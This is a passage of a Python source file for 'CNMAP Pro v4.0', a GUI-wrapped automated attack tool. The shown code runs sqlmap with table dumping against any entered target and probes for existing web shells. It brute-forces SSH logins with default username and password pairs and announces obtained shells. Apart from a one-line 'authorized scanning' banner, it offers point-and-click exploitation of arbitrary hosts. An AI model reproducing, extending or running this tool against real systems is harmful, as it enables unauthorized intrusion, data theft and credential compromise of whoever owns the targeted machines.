        tk.Button(quick_frame, text="[⚡] SQLi Auto", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#ffaa00', bd=1, relief='solid', pady=8,
                 command=self.quick_sqli).pack(fill='x', pady=2)
        
        tk.Button(quick_frame, text="[🚀] RCE Auto", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#ff0044', bd=1, relief='solid', pady=8,
                 command=self.quick_rce).pack(fill='x', pady=2)
        
        tk.Button(quick_frame, text="[🔑] Creds Brute", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#00ffff', bd=1, relief='solid', pady=8,
                 command=self.quick_brute).pack(fill='x', pady=2)
        
        # Right Panel - Output
        right = tk.Frame(main, bg='#0a0a0a')
        right.pack(side='right', fill='both', expand=True)
        
        # Output toolbar
        toolbar = tk.Frame(right, bg='#1a1a1a', pady=5)
        toolbar.pack(fill='x')
        
        tk.Label(toolbar, text="[💻] LIVE OUTPUT AUDIT LOG", font=('Consolas', 12, 'bold'),
                bg='#1a1a1a', fg='#00ffff').pack(side='left')
        
        tk.Button(toolbar, text="[🧹] Clear", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#ffffff', bd=1, relief='solid', padx=10,
                 command=self.clear_output).pack(side='right', padx=2)
        
        tk.Button(toolbar, text="[💾] Save", font=('Consolas', 10),
                 bg='#2a2a2a', fg='#00ff41', bd=1, relief='solid', padx=10,
                 command=self.save_output).pack(side='right', padx=2)
        
        # Output text
        self.txt_output = scrolledtext.ScrolledText(right,
                                                   bg='#000000', fg='#00ff41',
                                                   font=('Consolas', 10),
                                                   insertbackground='#00ff41',
                                                   bd=2, relief='solid')
        self.txt_output.pack(fill='both', expand=True)
        
        self.txt_output.tag_config("RED", foreground='#ff0044')
        self.txt_output.tag_config("GREEN", foreground='#00ff41')
        self.txt_output.tag_config("YELLOW", foreground='#ffaa00')
        self.txt_output.tag_config("PURPLE", foreground='#ff00ff')
        self.txt_output.tag_config("CYAN", foreground='#00ffff')
        self.txt_output.tag_config("BOLD", font=('Consolas', 10, 'bold'))
        
        # Initial message
        self.print_output("CNMAP Pro v4.0 - Full Meal Deal Loaded\n", "PURPLE")
        self.print_output("[+] Ready for authorized scanning & auditing\n", "GREEN")
        self.print_output("[!] Enter target IP/URL and click START\n\n", "YELLOW")
    
    def print_output(self, text, tag=None):
        """Print to output with color"""
        self.txt_output.insert(tk.END, text, tag)
        self.txt_output.see(tk.END)
        self.root.update()
    
    def clear_output(self):
        """Clear output"""
        self.txt_output.delete("1.0", tk.END)
    
    def save_output(self):
        """Save output to file"""
        content = self.txt_output.get("1.0", tk.END)
        if content.strip():
            filepath = filedialog.asksaveasfilename(defaultextension=".txt",
                                                  filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")])
            if filepath:
                with open(filepath, 'w') as f:
                    f.write(content)
                messagebox.showinfo("Saved", f"Output saved to {filepath}")
    
    def start_attack(self):
        """Start automatic attack"""
        target = self.target_var.get().strip()
        if not target:
            messagebox.showerror("Error", "Please enter a target IP or URL")
            return
        
        self.running = True
        self.btn_start.config(state='disabled', bg='#333333')
        self.btn_stop.config(state='normal')
        self.lbl_status.config(text="[+] Status: Auditing Target...", fg='#ffaa00')
        
        # Clear previous output
        self.clear_output()
        
        self.print_output(f"\n{'='*60}\n", "YELLOW")
        self.print_output(f"[🎯] TARGET: {target}\n", "PURPLE")
        self.print_output(f"[⏱] TIME: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n", "YELLOW")
        self.print_output(f"{'='*60}\n\n", "YELLOW")
        
        # Run attack in separate thread
        threading.Thread(target=self._run_attack, args=(target,), daemon=True).start()
    
    def _run_attack(self, target):
        """Run attack in background thread"""
        try:
            # Redirect output to GUI
            old_stdout = sys.stdout
            sys.stdout = self
            
            result = self.engine.auto_attack(target)
            
            # Update GUI
            self.root.after(0, self._update_results, result)
            
            sys.stdout = old_stdout
            
        except Exception as e:
            self.print_output(f"\n{self.engine.RED}[!] Error: {e}{self.engine.END}\n", "RED")
        finally:
            self.root.after(0, self._attack_complete)
    
    def write(self, text):
        """Redirect stdout to GUI"""
        # Remove ANSI codes
        text = re.sub(r'\033\[[0-9;]*m', '', text)
        
        # Color mapping
        if '[!]' in text or 'VULNERABLE' in text or 'found' in text:
            self.root.after(0, self.print_output, text, "RED")
        elif '[✔]' in text or 'success' in text.lower():
            self.root.after(0, self.print_output, text, "GREEN")
        elif '[!]' in text or 'warning' in text.lower():
            self.root.after(0, self.print_output, text, "YELLOW")
        elif '[+]' in text or 'phase' in text.lower():
            self.root.after(0, self.print_output, text, "CYAN")
        elif '[💥]' in text:
            self.root.after(0, self.print_output, text, "PURPLE")
        else:
            self.root.after(0, self.print_output, text, None)
    
    def flush(self):
        """Required for stdout redirection"""
        pass
    
    def _update_results(self, result):
        """Update GUI with results"""
        vulns = len(result.get('vulnerabilities', []))
        creds = len(result.get('credentials', []))
        shells = len(result.get('shells', []))
        
        self.lbl_vulns.config(text=f"[🔍] Vulnerabilities: {vulns}")
        self.lbl_shells.config(text=f"[💥] Shells: {shells}")
        
        if shells > 0:
            self.lbl_status.config(text="[💥] Status: SHELL OBTAINED!", fg='#ff0044')
        elif vulns > 0:
            self.lbl_status.config(text="[!] Status: Vulnerabilities Found", fg='#ffaa00')
        else:
            self.lbl_status.config(text="[✔] Status: Scan Complete", fg='#00ff41')
    
    def _attack_complete(self):
        """Called when attack completes"""
        self.running = False
        self.btn_start.config(state='normal', bg='#00ff41')
        self.btn_stop.config(state='disabled')
        
        if "SHELL OBTAINED" not in self.lbl_status.cget('text'):
            self.lbl_status.config(text="[+] Status: Ready", fg='#00ff41')
        
        self.print_output("\n[✔] Attack Complete!\n", "GREEN")
    
    def stop_attack(self):
        """Stop attack"""
        self.running = False
        self.btn_start.config(state='normal', bg='#00ff41')
        self.btn_stop.config(state='disabled')
        self.lbl_status.config(text="[⏹] Status: Stopped by User", fg='#ff0044')
        self.print_output("\n[❌] Attack stopped by user\n", "RED")
    
    def quick_sqli(self):
        """Quick SQL injection"""
        target = self.target_var.get().strip()
        if target:
            self.print_output(f"\n[+] Starting SQLi on {target}...\n", "YELLOW")
            threading.Thread(target=self._quick_sqli_thread, args=(target,), daemon=True).start()
    
    def _quick_sqli_thread(self, target):
        try:
            cmd = ['sqlmap', '-u', f'http://{target}', '--batch', '--level=3', '--risk=2', '--dump']
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
            self.root.after(0, self.print_output, f"SQLi Results:\n{result.stdout}\n", "GREEN")
        except Exception as e:
            self.root.after(0, self.print_output, f"Error: {e}\n", "RED")
    
    def quick_rce(self):
        """Quick RCE check"""
        target = self.target_var.get().strip()
        if target:
            self.print_output(f"\n[+] Starting RCE check on {target}...\n", "YELLOW")
            threading.Thread(target=self._quick_rce_thread, args=(target,), daemon=True).start()
    
    def _quick_rce_thread(self, target):
        try:
            # Test common RCE endpoints
            endpoints = ['/cgi-bin/', '/cmd.php', '/shell.php', '/exec.php']
            for endpoint in endpoints:
                url = f"http://{target}{endpoint}"
                try:
                    response = requests.get(url, timeout=3)
                    if response.status_code == 200:
                        self.root.after(0, self.print_output, f"[!] Possible RCE: {url}\n", "RED")
                except:
                    pass
        except Exception as e:
            self.root.after(0, self.print_output, f"Error: {e}\n", "RED")
    
    def quick_brute(self):
        """Quick credential brute force"""
        target = self.target_var.get().strip()
        if target:
            self.print_output(f"\n[+] Starting credential brute force on {target}...\n", "YELLOW")
            threading.Thread(target=self._quick_brute_thread, args=(target,), daemon=True).start()
    
    def _quick_brute_thread(self, target):
        try:
            # Try SSH
            for user in ['admin', 'root', 'user']:
                for passwd in ['admin', 'password', '123456']:
                    try:
                        ssh = paramiko.SSHClient()
                        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                        ssh.connect(target, username=user, password=passwd, timeout=2)
                        self.root.after(0, self.print_output, f"[✔] SSH Creds: {user}:{passwd}\n", "GREEN")
                        ssh.close()
                        return
                    except:
                        pass
        except Exception as e:
            self.root.after(0, self.print_output, f"Error: {e}\n", "RED")
    
    def run(self):
        """Run GUI"""
        self.root.mainloop()


# ===================================================================
# [+] MAIN
# ===================================================================

def main():
    print("""
==================================================
CNMAP Pro v4.0 - "FULL MEAL DEAL" EDITION
-------------------------------------------------------------------
? 100% AUTOMATED - Just enter IP/URL and watch!
[+] Reconnaissance -> Vulnerability Scan -> Exploitation -> Report
[+] All in ONE CLICK!
==================================================
    """)
    
    # Check requirements
    missing = []
    for tool in ['nmap', 'sqlmap']:
        if not shutil.which(tool):
            missing.append(tool)
    
    if missing:
        print(f"[!] Missing tools: {', '.join(missing)}")
        print("Install: sudo apt install " + " ".join(missing))
    
    # Start GUI
    try:
        app = CNMAPProGUI()
        app.run()
    except:
        # Fallback to CLI if GUI fails
        print("\n[!] GUI failed, falling back to CLI mode...\n")
        target = input("Enter target IP/URL: ").strip()
        if target:
            engine = AutoExploitEngine()
            engine.auto_attack(target)


if __name__ == "__main__":
    main()